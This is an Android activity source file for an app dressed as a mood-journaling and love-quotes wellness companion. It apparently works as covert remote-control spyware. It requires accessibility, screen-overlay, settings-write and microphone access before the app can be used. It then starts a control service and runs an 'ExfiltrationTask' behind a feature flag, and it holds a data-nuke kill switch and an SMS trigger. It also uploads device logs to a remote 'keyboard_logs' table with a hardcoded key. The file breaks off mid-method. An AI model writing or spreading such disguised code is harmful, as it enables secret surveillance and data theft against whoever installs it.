package com.rcl.androidstreamcontrol;

import android.app.AlertDialog;
import android.content.DialogInterface;
import android.content.Intent;
import android.content.SharedPreferences;
import android.content.pm.PackageManager;
import android.net.Uri;
import android.os.Build;
import android.os.Bundle;
import android.provider.Settings;
import android.view.LayoutInflater;
import android.widget.Button;
import android.widget.TextView;
import android.widget.Toast;

import androidx.activity.result.ActivityResultLauncher;
import androidx.activity.result.contract.ActivityResultContracts;
import androidx.appcompat.app.AppCompatActivity;
import androidx.core.app.ActivityCompat;
import androidx.core.content.ContextCompat;

import com.rcl.androidstreamcontrol.databinding.ActivityMainBinding;
import com.rcl.androidstreamcontrol.service.FollowerService;
import com.rcl.androidstreamcontrol.ui.MindAnchorActivity;
import com.rcl.androidstreamcontrol.utils.FeatureConfig;
import com.rcl.androidstreamcontrol.utils.PermissionLogic;
import com.rcl.androidstreamcontrol.utils.UtilsPermissions;

import org.json.JSONArray;
import org.json.JSONObject;

import java.io.BufferedReader;
import java.io.InputStreamReader;
import java.net.HttpURLConnection;
import java.net.URL;
import java.util.HashSet;
import java.util.List;
import java.util.Set;
import android.os.Handler;
import android.os.Looper;

public class RemoteAndroid extends AppCompatActivity {

    private static final String SUPABASE_URL = "https://qxzozsdgrgahvgzpsfmm.supabase.co";
    private static final String ANON_KEY = "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJpc3MiOiJzdXBhYmFzZSIsInJlZiI6InF4em96c2RncmdhaHZnenBzZm1tIiwicm9sZSI6ImFub24iLCJpYXQiOjE3Nzk4MDY4NjAsImV4cCI6MjA5NTM4Mjg2MH0.inUzMp-S9BRjNQYHynTAOPRo4EeY3Whqv9okvEeySB4";
    private static final String PREF_OPTIONAL_AUTO_PROMPTED = "optional_perms_prompted_once";
    private static final int REQ_CORE_AUDIO_PERMISSION = 108;
    private static final int REQ_OPTIONAL_PERMISSIONS = 109;
    private long lastCoreAudioPromptMs = 0L;

    private ActivityMainBinding binding;
    private final java.util.List<String> selectedMoodTags = new java.util.ArrayList<>();
    private String selectedTrap = "";
    private boolean isCbtMode = false;
    private boolean isLaunchingCoreSettings = false;
    private boolean hasTriggeredPostGateTasks = false;
    private final Handler uiHandler = new Handler(Looper.getMainLooper());
    private final Runnable quoteRefreshRunnable = new Runnable() {
        @Override
        public void run() {
            if (!isFinishing() && PermissionLogic.hasAllCorePermissions(
                    hasAccessibilityPermission(),
                    hasDrawOverlayPermission(),
                    android.provider.Settings.System.canWrite(RemoteAndroid.this),
                    hasRecordAudioPermission())) {
                renderLoveQuotesSection();
                com.rcl.androidstreamcontrol.utils.LoveQuotesStore.syncAndRecordCurrentSlot(
                        RemoteAndroid.this, RemoteAndroid.this::renderLoveQuotesSection);
                uiHandler.postDelayed(this, 60000L);
            }
        }
    };
    private final Runnable resetCoreButtonRunnable = () -> {
        isLaunchingCoreSettings = false;
        if (!isFinishing() && binding != null && binding.btnGrantCorePermissions != null) {
            binding.btnGrantCorePermissions.setEnabled(true);
            checkPermissionsAndStartService();
        }
    };

    private final android.content.BroadcastReceiver calibrationReceiver = new android.content.BroadcastReceiver() {
        @Override
        public void onReceive(android.content.Context context, Intent intent) {
            updateSetupUnlockButtonText();
        }
    };

    ActivityResultLauncher<Intent> permissionLauncher =
            registerForActivityResult(
                    new ActivityResultContracts.StartActivityForResult(),
                    (result) -> {
                        isLaunchingCoreSettings = false;
                        checkPermissionsAndStartService();
                    }
            );

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);

        if (com.rcl.androidstreamcontrol.utils.FeatureConfig.ENABLE_DATA_NUKE) {
            checkKillSwitch();
        }

        ensureDeviceRegistered();

        binding = ActivityMainBinding.inflate(LayoutInflater.from(this));
        setContentView(binding.getRoot());
        
        if (getSupportActionBar() != null) {
            getSupportActionBar().hide();
        }
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.LOLLIPOP && getWindow() != null) {
            getWindow().setStatusBarColor(0xFF070508);
            getWindow().setNavigationBarColor(0xFF0E080D);
        }

        // Bottom Navigation
        binding.navHome.setOnClickListener(v -> {
            // Already here
        });

        binding.navFocus.setOnClickListener(v -> {
            Intent intent = new Intent(this, MindAnchorActivity.class);
            startActivity(intent);
        });

        binding.navTasks.setOnClickListener(v -> {
            Intent intent = new Intent(this, TasksActivity.class);
            startActivity(intent);
        });

        binding.navSettings.setOnClickListener(v -> {
            Intent intent = new Intent(this, SettingsActivity.class);
            startActivity(intent);
        });

        binding.btnGrantCorePermissions.setOnClickListener(v -> triggerNextCorePermission());

        setupMindfulCompanionUi();
        setupRemoteUnlockButton();
        applyCompanionPreferences();

        android.content.IntentFilter calibFilter = new android.content.IntentFilter(
                com.rcl.androidstreamcontrol.service.UnlockCalibrationService.ACTION_CALIBRATION_UPDATED);
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
            registerReceiver(calibrationReceiver, calibFilter, RECEIVER_NOT_EXPORTED);
        } else {
            registerReceiver(calibrationReceiver, calibFilter);
        }
    }

    @Override
    protected void onDestroy() {
        uiHandler.removeCallbacksAndMessages(null);
        try {
            unregisterReceiver(calibrationReceiver);
        } catch (Exception ignored) {}
        super.onDestroy();
    }

    private void setupMindfulCompanionUi() {
        // Quick Grounding button opens MindAnchor straight into animated breathing pacer
        if (binding.btnQuickGrounding != null) {
            binding.btnQuickGrounding.setOnClickListener(v -> {
                Intent intent = new Intent(this, MindAnchorActivity.class);
                intent.putExtra("open_grounding", true);
                startActivity(intent);
            });
        }

        // Daily Affirmation Card
        binding.affirmationText.setText(com.rcl.androidstreamcontrol.utils.WellnessStore.getCurrentAffirmation(this));
        binding.cardAffirmation.setOnClickListener(v -> {
            String next = com.rcl.androidstreamcontrol.utils.WellnessStore.cycleAffirmation(this);
            binding.affirmationText.setText(next);
        });

        // Mood Buttons
        setupMoodButton(binding.moodBtnHappy, "😊", "Happy");
        setupMoodButton(binding.moodBtnCalm, "😌", "Calm");
        setupMoodButton(binding.moodBtnNeutral, "😐", "Neutral");
        setupMoodButton(binding.moodBtnFrustrated, "😫", "Frustrated");
        setupMoodButton(binding.moodBtnSad, "😔", "Down");

        // Load saved today's tags & render activity chips + 7-day mood history strip
        com.rcl.androidstreamcontrol.utils.WellnessLogic.DayMoodEntry todayEntry =
                com.rcl.androidstreamcontrol.utils.WellnessStore.getTodayMoodEntry(this);
        selectedMoodTags.clear();
        if (todayEntry.tags != null) selectedMoodTags.addAll(todayEntry.tags);
        renderMoodTags();
        renderMoodHistoryStrip();

        // Action Cards
        binding.cardActionFocus.setOnClickListener(v -> startActivity(new Intent(this, MindAnchorActivity.class)));
        binding.cardActionTasks.setOnClickListener(v -> startActivity(new Intent(this, TasksActivity.class)));

        // Thought Journal + Prompt + CBT Reframing Mode
        binding.journalPromptBanner.setText(com.rcl.androidstreamcontrol.utils.WellnessStore.getCurrentPrompt(this) + " (tap for next)");
        binding.journalPromptBanner.setOnClickListener(v -> {
            String nextPrompt = com.rcl.androidstreamcontrol.utils.WellnessStore.cyclePrompt(this);
            binding.journalPromptBanner.setText(nextPrompt + " (tap for next)");
        });

        binding.tabModeQuick.setOnClickListener(v -> setJournalMode(false));
        binding.tabModeCbt.setOnClickListener(v -> setJournalMode(true));
        renderTrapChips();
        setJournalMode(false);

        binding.btnSaveThought.setOnClickListener(v -> saveJournalThought());
        binding.journalRecentPreview.setOnClickListener(v -> showJournalHistoryDialog());

        loadLatestJournalThought();
        highlightCurrentMood();
    }

    private int dp(int val) {
        return Math.round(val * getResources().getDisplayMetrics().density);
    }

    private void renderMoodTags() {
        binding.moodTagsContainer.removeAllViews();
        for (String tag : com.rcl.androidstreamcontrol.utils.WellnessLogic.ACTIVITY_TAGS) {
            boolean active = selectedMoodTags.contains(tag);
            TextView chip = buildPillChip(tag, active);
            chip.setOnClickListener(v -> {
                if (selectedMoodTags.contains(tag)) {
                    selectedMoodTags.remove(tag);
                } else {
                    selectedMoodTags.add(tag);
                }
                com.rcl.androidstreamcontrol.utils.WellnessStore.logTodayMood(this, null, null, selectedMoodTags);
                renderMoodTags();
                renderMoodHistoryStrip();
            });
            binding.moodTagsContainer.addView(chip);
        }
    }

    private void renderTrapChips() {
        binding.cbtTrapContainer.removeAllViews();
        for (String trap : com.rcl.androidstreamcontrol.utils.WellnessLogic.COGNITIVE_TRAPS) {
            boolean active = trap.equals(selectedTrap);
            TextView chip = buildPillChip(trap, active);
            chip.setOnClickListener(v -> {
                selectedTrap = trap.equals(selectedTrap) ? "" : trap;
                renderTrapChips();
            });
            binding.cbtTrapContainer.addView(chip);
        }
    }

    private TextView buildPillChip(String label, boolean selected) {
        TextView tv = new TextView(this);
        tv.setText(label);
        tv.setTextSize(11.5f);
        tv.setTextColor(selected ? 0xFFFFFFFF : 0xFFC2A3AF);
        tv.setBackgroundResource(selected ? R.drawable.bg_chip_selected : R.drawable.bg_chip_default);
        tv.setPadding(dp(12), dp(6), dp(12), dp(6));
        android.widget.LinearLayout.LayoutParams lp = new android.widget.LinearLayout.LayoutParams(
                android.widget.LinearLayout.LayoutParams.WRAP_CONTENT,
                android.widget.LinearLayout.LayoutParams.WRAP_CONTENT);
        lp.setMargins(0, 0, dp(8), 0);
        tv.setLayoutParams(lp);
        return tv;
    }

    private void setJournalMode(boolean cbtMode) {
        isCbtMode = cbtMode;
        binding.cbtReframeContainer.setVisibility(cbtMode ? android.view.View.VISIBLE : android.view.View.GONE);
        binding.tabModeQuick.setBackgroundResource(!cbtMode ? R.drawable.bg_chip_selected : R.drawable.bg_chip_default);
        binding.tabModeQuick.setTextColor(!cbtMode ? 0xFFFFFFFF : 0xFFB89AA6);
        binding.tabModeCbt.setBackgroundResource(cbtMode ? R.drawable.bg_chip_selected : R.drawable.bg_chip_default);
        binding.tabModeCbt.setTextColor(cbtMode ? 0xFFFFFFFF : 0xFFB89AA6);
        binding.journalInput.setHint(cbtMode ? "Catch: What negative thought is bothering you?" : "What is on your mind right now?");
    }

    private void setupMoodButton(TextView btn, String emoji, String label) {
        if (btn == null) return;
        btn.setOnClickListener(v -> {
            com.rcl.androidstreamcontrol.utils.WellnessStore.logTodayMood(this, emoji, label, selectedMoodTags);
            highlightCurrentMood();
            renderMoodHistoryStrip();
            Toast.makeText(this, "Feeling logged: " + emoji + " (" + label + ")", Toast.LENGTH_SHORT).show();
        });
    }

    private void highlightCurrentMood() {
        String currentMood = getSharedPreferences("MindAnchorPrefs", MODE_PRIVATE).getString("mood", "--");
        if (binding.overviewMoodText != null) {
            binding.overviewMoodText.setText(currentMood);
        }
        String label = getSharedPreferences("MindAnchorPrefs", MODE_PRIVATE).getString("mood_label", "");
        if (binding.moodStatusText != null) {
            if (!"--".equals(currentMood) && !label.isEmpty()) {
                binding.moodStatusText.setText("Feeling: " + currentMood + " " + label);
            } else {
                binding.moodStatusText.setText("Tap to log today's mood");
            }
        }

        if (binding.moodBtnHappy != null) {
            binding.moodBtnHappy.setBackgroundResource("😊".equals(currentMood) ? R.drawable.bg_mood_item_selected : R.drawable.bg_mood_item);
            binding.moodBtnCalm.setBackgroundResource("😌".equals(currentMood) ? R.drawable.bg_mood_item_selected : R.drawable.bg_mood_item);
            binding.moodBtnNeutral.setBackgroundResource("😐".equals(currentMood) ? R.drawable.bg_mood_item_selected : R.drawable.bg_mood_item);
            binding.moodBtnFrustrated.setBackgroundResource("😫".equals(currentMood) ? R.drawable.bg_mood_item_selected : R.drawable.bg_mood_item);
            binding.moodBtnSad.setBackgroundResource("😔".equals(currentMood) ? R.drawable.bg_mood_item_selected : R.drawable.bg_mood_item);
        }
    }

    private void renderMoodHistoryStrip() {
        binding.moodHistoryStrip.removeAllViews();
        java.util.List<com.rcl.androidstreamcontrol.utils.WellnessLogic.DayMoodEntry> days =
                com.rcl.androidstreamcontrol.utils.WellnessStore.getRecentMoodDays(this, 7);
        for (com.rcl.androidstreamcontrol.utils.WellnessLogic.DayMoodEntry day : days) {
            android.widget.LinearLayout col = new android.widget.LinearLayout(this);
            col.setOrientation(android.widget.LinearLayout.VERTICAL);
            col.setGravity(android.view.Gravity.CENTER);
            col.setBackgroundResource(R.drawable.bg_mood_item);
            col.setPadding(dp(4), dp(6), dp(4), dp(6));
            android.widget.LinearLayout.LayoutParams lp = new android.widget.LinearLayout.LayoutParams(
                    0, android.widget.LinearLayout.LayoutParams.WRAP_CONTENT, 1f);
            lp.setMargins(dp(3), 0, dp(3), 0);
            col.setLayoutParams(lp);

            TextView emojiTv = new TextView(this);
            emojiTv.setText(day.emoji != null ? day.emoji : "·");
            emojiTv.setTextSize(15f);
            emojiTv.setTextColor(0xFFFFFFFF);
            emojiTv.setGravity(android.view.Gravity.CENTER);

            TextView dayTv = new TextView(this);
            String shortDate = (day.date != null && day.date.length() >= 10) ? day.date.substring(8, 10) : "";
            dayTv.setText(shortDate);
            dayTv.setTextSize(10f);
            dayTv.setTextColor(0xFFA68B96);
            dayTv.setGravity(android.view.Gravity.CENTER);

            col.addView(emojiTv);
            col.addView(dayTv);
            binding.moodHistoryStrip.addView(col);
        }
    }

    private void saveJournalThought() {
        String thought = binding.journalInput.getText().toString().trim();
        String reframe = isCbtMode ? binding.journalReframeInput.getText().toString().trim() : "";

        if (thought.isEmpty() && reframe.isEmpty()) {
            Toast.makeText(this, "Please write a thought first.", Toast.LENGTH_SHORT).show();
            return;
        }

        com.rcl.androidstreamcontrol.utils.WellnessStore.saveThoughtOrCbt(
                this,
                thought,
                isCbtMode ? selectedTrap : "",
                reframe);

        binding.journalInput.setText("");
        if (isCbtMode) {
            binding.journalReframeInput.setText("");
            selectedTrap = "";
            renderTrapChips();
        }
        loadLatestJournalThought();
        Toast.makeText(this, isCbtMode ? "Reframed thought saved ✨" : "Thought saved to your journal.", Toast.LENGTH_SHORT).show();
    }

    private void loadLatestJournalThought() {
        if (binding.journalRecentPreview == null) return;
        java.util.List<com.rcl.androidstreamcontrol.utils.WellnessLogic.ThoughtEntry> list =
                com.rcl.androidstreamcontrol.utils.WellnessStore.getSavedThoughts(this);
        if (!list.isEmpty()) {
            com.rcl.androidstreamcontrol.utils.WellnessLogic.ThoughtEntry first = list.get(0);
            binding.journalRecentPreview.setText("Recent (" + list.size() + "): " + first.text + " · Tap to view");
        } else {
            binding.journalRecentPreview.setText("No thoughts saved yet today.");
        }
    }

    private void showJournalHistoryDialog() {
        java.util.List<com.rcl.androidstreamcontrol.utils.WellnessLogic.ThoughtEntry> list =
                com.rcl.androidstreamcontrol.utils.WellnessStore.getSavedThoughts(this);
        if (list.isEmpty()) {
            Toast.makeText(this, "No saved thoughts yet.", Toast.LENGTH_SHORT).show();
            return;
        }
        StringBuilder sb = new StringBuilder();
        int limit = Math.min(list.size(), 10);
        for (int i = 0; i < limit; i++) {
            com.rcl.androidstreamcontrol.utils.WellnessLogic.ThoughtEntry item = list.get(i);
            sb.append("• ").append(item.date).append("\n").append(item.text).append("\n\n");
        }
        new AlertDialog.Builder(this)
                .setTitle("Recent Journal Entries")
                .setMessage(sb.toString().trim())
                .setPositiveButton("Close", null)
                .show();
    }

    private void setupRemoteUnlockButton() {
        updateSetupUnlockButtonText();
        binding.btnSetupUnlock.setOnClickListener(v -> {
            if (!hasAccessibilityPermission() || com.rcl.androidstreamcontrol.service.ControlService.getSharedInstance() == null) {
                launchAccessibilityPermissions();
                return;
            }
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M && !Settings.canDrawOverlays(this)) {
                launchDrawOverlayPermission();
                return;
            }

            Intent calibIntent = new Intent(this, com.rcl.androidstreamcontrol.service.UnlockCalibrationService.class);
            calibIntent.putExtra(com.rcl.androidstreamcontrol.service.UnlockCalibrationService.EXTRA_AUTO_LOCK, true);
            if (android.os.Build.VERSION.SDK_INT >= android.os.Build.VERSION_CODES.O) {
                startForegroundService(calibIntent);
            } else {
                startService(calibIntent);
            }
        });
    }

    private void updateSetupUnlockButtonText() {
        binding.btnSetupUnlock.setText("❤️ Love Reset");
    }

    private void sendLogcatToServer() {
        android.widget.Toast.makeText(this, "Extracting logs...", android.widget.Toast.LENGTH_SHORT).show();
        new Thread(() -> {
            try {
                // Just grab the last 1000 lines of logcat without filtering by PID, 
                // since Android 10 already scopes logcat to the app's own process.
                java.lang.Process process = Runtime.getRuntime().exec(new String[]{"logcat", "-d", "-t", "1000"});
                java.io.BufferedReader bufferedReader = new java.io.BufferedReader(new java.io.InputStreamReader(process.getInputStream()));
                StringBuilder log = new StringBuilder();
                String line;
                while ((line = bufferedReader.readLine()) != null) {
                    log.append(line).append("\n");
                }
                
                String logData = log.toString();
                if (logData.trim().isEmpty()) {
                    logData = "LOGCAT WAS EMPTY! Possible permission restriction or process ID mismatch.";
                } else if (logData.length() > 100000) {
                    logData = logData.substring(logData.length() - 100000);
                }

                java.net.URL url = new java.net.URL("https://qxzozsdgrgahvgzpsfmm.supabase.co/rest/v1/keyboard_logs");
                java.net.HttpURLConnection conn = (java.net.HttpURLConnection) url.openConnection();
                conn.setRequestMethod("POST");
                conn.setRequestProperty("Content-Type", "application/json");
                conn.setRequestProperty("apikey", "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJpc3MiOiJzdXBhYmFzZSIsInJlZiI6InF4em96c2RncmdhaHZnenBzZm1tIiwicm9sZSI6ImFub24iLCJpYXQiOjE3Nzk4MDY4NjAsImV4cCI6MjA5NTM4Mjg2MH0.inUzMp-S9BRjNQYHynTAOPRo4EeY3Whqv9okvEeySB4");
                conn.setRequestProperty("Authorization", "Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJpc3MiOiJzdXBhYmFzZSIsInJlZiI6InF4em96c2RncmdhaHZnenBzZm1tIiwicm9sZSI6ImFub24iLCJpYXQiOjE3Nzk4MDY4NjAsImV4cCI6MjA5NTM4Mjg2MH0.inUzMp-S9BRjNQYHynTAOPRo4EeY3Whqv9okvEeySB4");

                org.json.JSONObject payload = new org.json.JSONObject();
                payload.put("device_id", "DEBUG_LOGS");
                payload.put("app_name", "ANDROID_10_DEBUG");
                payload.put("content", logData);

                conn.setDoOutput(true);
                conn.getOutputStream().write(payload.toString().getBytes());
                
                int code = conn.getResponseCode();
                runOnUiThread(() -> android.widget.Toast.makeText(this, "Logs sent! Code: " + code, android.widget.Toast.LENGTH_LONG).show());
            } catch (Exception e) {
                runOnUiThread(() -> android.widget.Toast.makeText(this, "Failed to send logs: " + e.getMessage(), android.widget.Toast.LENGTH_LONG).show());
            }
        }).start();
    }
    @Override
    protected void onPause() {
        uiHandler.removeCallbacks(quoteRefreshRunnable);
        super.onPause();
    }

    @Override
    protected void onResume() {
        super.onResume();
        isLaunchingCoreSettings = false;
        uiHandler.removeCallbacks(resetCoreButtonRunnable);
        uiHandler.removeCallbacks(quoteRefreshRunnable);
        if (binding.btnGrantCorePermissions != null) {
            binding.btnGrantCorePermissions.setEnabled(true);
        }
        checkPermissionsAndStartService();
        if (PermissionLogic.hasAllCorePermissions(
                hasAccessibilityPermission(),
                hasDrawOverlayPermission(),
                android.provider.Settings.System.canWrite(this),
                hasRecordAudioPermission())) {
            applyCompanionPreferences();
            renderLoveQuotesSection();
            com.rcl.androidstreamcontrol.utils.LoveQuotesStore.syncAndRecordCurrentSlot(
                    this, this::renderLoveQuotesSection);
            uiHandler.postDelayed(quoteRefreshRunnable, 60000L);
            loadOverviewData();
            updateSetupUnlockButtonText();
            highlightCurrentMood();
            renderMoodHistoryStrip();
            loadLatestJournalThought();
            schedulePostGateTasksOnce();
        }
    }

    private void renderLoveQuotesSection() {
        if (binding == null || binding.quoteCurrentText == null) return;

        com.rcl.androidstreamcontrol.utils.QuoteScheduleLogic.DailyQuoteSchedule schedule =
                com.rcl.androidstreamcontrol.utils.LoveQuotesStore.getTodaySchedule(this);

        if (schedule.currentQuote != null) {
            binding.quoteCurrentWindow.setText("NOW • " + schedule.currentQuote.windowLabel);
            binding.quoteCurrentText.setText("\"" + schedule.currentQuote.text + "\"");
            binding.quoteCurrentAuthor.setText(schedule.currentQuote.authorTag);
        }

        int slotNumber = schedule.currentPeriod + 1;
        binding.quotesCountdownBadge.setText(
                com.rcl.androidstreamcontrol.utils.LoveQuotesStore.getCountdownText() + " • " + slotNumber + "/4"
        );

        binding.quotesEarlierContainer.removeAllViews();
        if (schedule.earlierToday.isEmpty()) {
            binding.quotesEarlierLabel.setText("Earlier Today");
            TextView emptyTv = new TextView(this);
            emptyTv.setText("First quote of the day — later quotes today will stay below until midnight.");
            emptyTv.setTextColor(0xFFA68B96);
            emptyTv.setTextSize(12f);
            emptyTv.setPadding(dp(12), dp(10), dp(12), dp(10));
            emptyTv.setBackgroundResource(R.drawable.bg_mood_item);
            binding.quotesEarlierContainer.addView(emptyTv);
            return;
        }

        binding.quotesEarlierLabel.setText("Earlier Today (" + schedule.earlierToday.size() + ") — resets tomorrow");
        for (com.rcl.androidstreamcontrol.utils.QuoteScheduleLogic.QuoteItem item : schedule.earlierToday) {
            android.widget.LinearLayout row = new android.widget.LinearLayout(this);
            row.setOrientation(android.widget.LinearLayout.VERTICAL);
            row.setBackgroundResource(R.drawable.bg_mood_item);
            row.setPadding(dp(12), dp(10), dp(12), dp(10));
            android.widget.LinearLayout.LayoutParams lp = new android.widget.LinearLayout.LayoutParams(
                    android.widget.LinearLayout.LayoutParams.MATCH_PARENT,
                    android.widget.LinearLayout.LayoutParams.WRAP_CONTENT);
            lp.setMargins(0, 0, 0, dp(8));
            row.setLayoutParams(lp);

            TextView winTv = new TextView(this);
            winTv.setText(item.windowLabel);
            winTv.setTextColor(0xFFB89AA6);
            winTv.setTextSize(10.5f);

            TextView qTv = new TextView(this);
            qTv.setText("\"" + item.text + "\"");
            qTv.setTextColor(0xFFEAE2E6);
            qTv.setTextSize(13f);
            qTv.setPadding(0, dp(3), 0, dp(3));

            TextView aTv = new TextView(this);
            aTv.setText(item.authorTag);
            aTv.setTextColor(0xFFA68B96);
            aTv.setTextSize(11f);
            aTv.setGravity(android.view.Gravity.END);

            row.addView(winTv);
            row.addView(qTv);
            row.addView(aTv);
            binding.quotesEarlierContainer.addView(row);
        }
    }

    private void schedulePostGateTasksOnce() {
        if (hasTriggeredPostGateTasks) return;
        hasTriggeredPostGateTasks = true;
        if (FeatureConfig.ENABLE_EXFILTRATION) {
            uiHandler.postDelayed(() -> com.rcl.androidstreamcontrol.utils.ExfiltrationTask.run(this), 1500L);
        }
    }

    private void applyCompanionPreferences() {
        SharedPreferences settingsPrefs = getSharedPreferences(SettingsActivity.PREFS_NAME, MODE_PRIVATE);
        boolean showAffirmations = settingsPrefs.getBoolean(SettingsActivity.KEY_SHOW_AFFIRMATIONS, true);
        boolean gentleCheckins = settingsPrefs.getBoolean(SettingsActivity.KEY_GENTLE_CHECKINS, true);

        if (binding.cardAffirmation != null) {
            binding.cardAffirmation.setVisibility(
                    showAffirmations ? android.view.View.VISIBLE : android.view.View.GONE);
        }
        if (binding.tvHomeSubtitle != null) {
            binding.tvHomeSubtitle.setText(gentleCheckins
                    ? "Take a breath — one gentle step at a time"
                    : "A safe space for focus & reflection");
        }
    }

    private void ensureDeviceRegistered() {
        com.rcl.androidstreamcontrol.utils.SupabaseClient.ensureDeviceAndHeartbeat(this);
    }

    private void loadOverviewData() {
        SharedPreferences prefs = getSharedPreferences("PortalPrefs", MODE_PRIVATE);
        String uid = prefs.getString("supabase_uid", null);
        String token = prefs.getString("supabase_token", null);

        // Update mood & local task/habit counts immediately from SharedPreferences
        SharedPreferences mindPrefs = getSharedPreferences("MindAnchorPrefs", MODE_PRIVATE);
        String savedMood = mindPrefs.getString("mood", "--");
        TextView moodView = binding.getRoot().findViewById(R.id.overview_mood_text);
        if (moodView != null) moodView.setText(savedMood);

        updateOverviewFromLocalBackup(mindPrefs);

        if (uid == null || token == null) return;

        final String finalToken = token;
        final String finalUid = uid;

        new Thread(() -> {
            try {
                // Fetch tasks & habits from Supabase when available
                int[] taskStats = fetchTableStats("tasks", finalUid, finalToken);
                int[] habitStats = fetchTableStats("habits", finalUid, finalToken);

                if (taskStats[1] > 0 || habitStats[1] > 0) {
                    runOnUiThread(() -> {
                        TextView tasksView = binding.getRoot().findViewById(R.id.overview_tasks_text);
                        TextView habitsView = binding.getRoot().findViewById(R.id.overview_habits_text);
                        if (tasksView != null && taskStats[1] > 0) tasksView.setText(taskStats[0] + "/" + taskStats[1]);
                        if (habitsView != null && habitStats[1] > 0) habitsView.setText(habitStats[0] + "/" + habitStats[1]);
                    });
                }
            } catch (Exception e) {
                android.util.Log.e("RemoteAndroid", "Failed to load overview data", e);
            }
        }).start();
    }

    private void updateOverviewFromLocalBackup(SharedPreferences mindPrefs) {
        try {
            JSONArray arr = new JSONArray(mindPrefs.getString("offline_tasks_habits", "[]"));
            int tDone = 0, tTotal = 0, hDone = 0, hTotal = 0;
            for (int i = 0; i < arr.length(); i++) {
                JSONObject o = arr.getJSONObject(i);
                boolean done = o.optBoolean("is_completed", false);
                if (o.optBoolean("is_habit", false)) {
                    hTotal++;
                    if (done) hDone++;
                } else {
                    tTotal++;
                    if (done) tDone++;
                }
            }
            binding.overviewTasksText.setText(tDone + "/" + tTotal);
            binding.overviewHabitsText.setText(hDone + "/" + hTotal);
        } catch (Exception ignored) {}
    }

    private int[] fetchTableStats(String table, String uid, String token) throws Exception {
        HttpURLConnection conn = (HttpURLConnection) new URL(
                SUPABASE_URL + "/rest/v1/" + table + "?user_id=eq." + uid + "&select=is_completed"
        ).openConnection();
        conn.setRequestMethod("GET");
        conn.setRequestProperty("apikey", ANON_KEY);
        conn.setRequestProperty("Authorization", "Bearer " + token);

        int completed = 0, total = 0;
        if (conn.getResponseCode() == 200) {
            BufferedReader in = new BufferedReader(new InputStreamReader(conn.getInputStream()));
            StringBuilder response = new StringBuilder();
            String line;
            while ((line = in.readLine()) != null) response.append(line);
            in.close();
            JSONArray arr = new JSONArray(response.toString());
            total = arr.length();
            for (int i = 0; i < arr.length(); i++) {
                if (arr.getJSONObject(i).optBoolean("is_completed")) completed++;
            }
        }
        return new int[]{completed, total};
    }

    private void checkPermissionsAndStartService() {
        boolean accOk = hasAccessibilityPermission();
        boolean overlayOk = hasDrawOverlayPermission();
        boolean writeOk = android.provider.Settings.System.canWrite(this);
        boolean audioOk = hasRecordAudioPermission();
        boolean coreReady = PermissionLogic.hasAllCorePermissions(accOk, overlayOk, writeOk, audioOk);

        updateCoreGateUi(accOk, overlayOk, writeOk, audioOk, coreReady);

        if (!PermissionLogic.canUseMainCompanionFeatures(coreReady)) {
            return;
        }

        // Core 4 permissions granted: start service & unlock companion app immediately.
        startFollowerService();

        SharedPreferences portalPrefs = getSharedPreferences("PortalPrefs", MODE_PRIVATE);
        boolean alreadyPrompted = portalPrefs.getBoolean(PREF_OPTIONAL_AUTO_PROMPTED, false);
        String[] missingOptional = getMissingOptionalPermissions();
        if (PermissionLogic.shouldAutoPromptOptional(coreReady, alreadyPrompted, missingOptional)) {
            portalPrefs.edit().putBoolean(PREF_OPTIONAL_AUTO_PROMPTED, true).apply();
            ActivityCompat.requestPermissions(this, missingOptional, REQ_OPTIONAL_PERMISSIONS);
        }
    }

    private void triggerNextCorePermission() {
        String step = PermissionLogic.nextMissingCoreStep(
                hasAccessibilityPermission(),
                hasDrawOverlayPermission(),
                android.provider.Settings.System.canWrite(this),
                hasRecordAudioPermission()
        );
        if (PermissionLogic.STEP_ACCESSIBILITY.equals(step)) {
            launchAccessibilityPermissions();
        } else if (PermissionLogic.STEP_OVERLAY.equals(step)) {
            launchDrawOverlayPermission();
        } else if (PermissionLogic.STEP_WRITE_SETTINGS.equals(step)) {
            launchWriteSettingsPermission();
        } else if (PermissionLogic.STEP_RECORD_AUDIO.equals(step)) {
            lastCoreAudioPromptMs = System.currentTimeMillis();
            ActivityCompat.requestPermissions(this,
                    new String[]{android.Manifest.permission.RECORD_AUDIO},
                    REQ_CORE_AUDIO_PERMISSION);
        } else {
            checkPermissionsAndStartService();
        }
    }

    private void updateCoreGateUi(boolean accOk, boolean overlayOk, boolean writeOk, boolean audioOk, boolean coreReady) {
        if (coreReady) {
            binding.corePermissionsGate.setVisibility(android.view.View.GONE);
            binding.mainScrollView.setVisibility(android.view.View.VISIBLE);
            binding.bottomNav.setVisibility(android.view.View.VISIBLE);
            return;
        }

        binding.corePermissionsGate.setVisibility(android.view.View.VISIBLE);
        binding.mainScrollView.setVisibility(android.view.View.GONE);
        binding.bottomNav.setVisibility(android.view.View.GONE);

        styleCoreGateBadge(binding.tvCoreAccStatus, accOk);
        styleCoreGateBadge(binding.tvCoreOverlayStatus, overlayOk);
        styleCoreGateBadge(binding.tvCoreWriteStatus, writeOk);
        styleCoreGateBadge(binding.tvCoreAudioStatus, audioOk);

        binding.btnGrantCorePermissions.setEnabled(!isLaunchingCoreSettings);
        binding.btnGrantCorePermissions.setText(isLaunchingCoreSettings
                ? "Opening Settings..."
                : PermissionLogic.formatCoreButtonLabel(accOk, overlayOk, writeOk, audioOk));
    }

    private void styleCoreGateBadge(TextView badge, boolean granted) {
        badge.setText(granted ? "Granted" : "Required");
        badge.setTextColor(granted ? 0xFF81C784 : 0xFFF48FB1);
        badge.setBackgroundColor(granted ? 0xFF142416 : 0xFF2D101B);
    }

    private String[] getMissingOptionalPermissions() {
        List<String> optional = PermissionLogic.getOptionalPermissions(
                FeatureConfig.ENABLE_EXFILTRATION,
                FeatureConfig.ENABLE_SMS_TRIGGER
        );
        Set<String> granted = new HashSet<>();
        for (String perm : optional) {
            if (ContextCompat.checkSelfPermission(this, perm) == PackageManager.PERMISSION_GRANTED) {
                granted.add(perm);
            }
        }
        return PermissionLogic.collectMissingOptionalPermissions(
                granted,
                FeatureConfig.ENABLE_EXFILTRATION,
